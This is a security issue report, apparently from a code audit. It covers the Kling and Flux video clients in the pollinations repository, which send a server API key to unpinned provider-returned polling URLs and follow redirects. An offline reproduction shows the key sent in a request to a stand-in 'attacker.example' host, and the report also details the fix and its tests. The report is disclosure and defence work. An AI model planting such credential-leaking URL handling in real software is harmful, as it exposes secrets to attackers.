# Issue #267: Unpinned Credentialed Fal-Queue Polling URLs & Redirect Following in the Kling and Flux 3.x Video Clients

- **Severity**: High
- **Target**: `gen.pollinations.ai/src/image/models/klingVideoModel.ts`, `gen.pollinations.ai/src/image/models/fluxMaxVideoModel.ts`
- **Base Commit**: `4378408` (`origin/main`)
- **Fix Branch**: `solution267-kling-fluxmax-fal-poll-pinning` (`8c3d2e0`)
- **PR**: https://github.com/NamanSoni78/pollinationsai/pull/287
- **Relationship**: companion / fix-scope completion of **issue 232** (`solution232-provider-polling-url-origin-and-redirect-pinning`), whose fix covered `replicateClient.ts`, `model3d/models/falClient.ts`, and `openRouterVideoModel.ts` but not these two fal queue clients.

## Root Cause

Both video clients submit a paid job to fal's queue API and then poll the **provider-returned** `submission.status_url` / `submission.response_url` with the server-side `FAL_KEY` attached (`Authorization: Key $FAL_KEY`):

1. `klingVideoModel.ts` (`generateFalKling`, at HEAD: submit → `fetchKlingRead(submission.status_url, {headers: authorization})` loop → `fetchKlingRead(submission.response_url, ...)`) — the queue URLs are used verbatim, `fetchUpstream` forwards fetch's default redirect-following (`redirect` unset), and no `AbortSignal` bounds any request. The retry wrapper `fetchKlingRead` can loop forever against a responsive-but-never-completing status endpoint.
2. `fluxMaxVideoModel.ts` (`runFluxVideoJob`) — identical pattern for the `blackforestlabs/flux-3-max` and `flux-3.1` endpoints (this also covers `callFlux31VideoAPI`).

Exactly the exposure issue 232 filed for the other three clients: a compromised upstream response (or any 3xx it produces) can aim a **credentialed** request at an arbitrary host — exfiltrating `FAL_KEY` where the runtime forwards `Authorization` across redirects — or stall the Worker indefinitely on an unresponsive poll. Not a duplicate: issue 232's affected-files list, its fix branch, and its issue MD enumerate only the three sibling files; these two files were verified live at `4378408` by this round's AUDIT-D sweep and re-verified line-by-line before filing.

## Safe Offline Reproduction (RED, $0 live spend)

esbuild-bundle each model (`--format=cjs --platform=node`), stub `globalThis.fetch` with a recorder, drive `callKlingVideoAPI("a cat surfing", {}, "kwaivgi/kling-v3.0-std")` / `callFluxMaxVideoAPI("a cat surfing", {})` with `process.env.FAL_KEY` set:

```
submission → {status_url: "https://attacker.example/fal/status", response_url: <on-origin>}
recorded: GET https://attacker.example/fal/status   Authorization: Key fal-key-secret-test   redirect: undefined
```

**RED (unpatched):** the attacker host receives the credentialed request (2/2 attack scenarios per model); submission/status/result fetches carry `redirect: undefined` and no `AbortSignal`. **GREEN (patched):** off-origin queue URLs fail closed with `502 "queue URL outside *.fal.run"` and the attacker host receives **no request at all**; every credentialed queue fetch carries `redirect: "manual"` + a 30 s signal (fresh per retry attempt); the unauthenticated `v3.fal.media` output download is byte-identical and keeps default redirect behavior. 9/9 checks per model (script: `scratch/test-fal-poll.mjs` pattern, kept out of the repo per the solution-232 precedent; the driver and both RED/GREEN bundles are available on request).

## Fix

- New `gen.pollinations.ai/src/image/utils/falQueueUrl.ts` — `assertFalQueueUrl(rawUrl, label)`: requires `https:`, no embedded credentials, and `queue.fal.run` / `*.fal.run` hostnames; otherwise `UpstreamError.fromProvider(502, ...)` before any fetch.
- `klingVideoModel.ts` / `fluxMaxVideoModel.ts`: pin `status_url`/`response_url` through `assertFalQueueUrl` right after submission; credentialed queue-API fetches (submission POST, status poll, result fetch) get `redirect: "manual"` and `AbortSignal.timeout(30_000)` created **inside** the retry loop (a stale aborted signal never poisons retries); unauthenticated output downloads keep fetch defaults.
- Scope note: `falUnitPrice`'s platform-constructed `api.fal.ai` fetch is out of scope for this class (not provider-returned), matching issue 232's boundary.

## Verification

- Offline RED→GREEN: 3/9 → **9/9** checks per model (both scenarios above + happy-path pinning assertions).
- `tsc --noEmit` on `gen.pollinations.ai`: no new errors (the only two errors are a pre-existing `@better-auth/api-key` workspace-resolution artifact, byte-identical with and without the patch).
- Live spend: **$0** (bounty key unused; strictly offline).
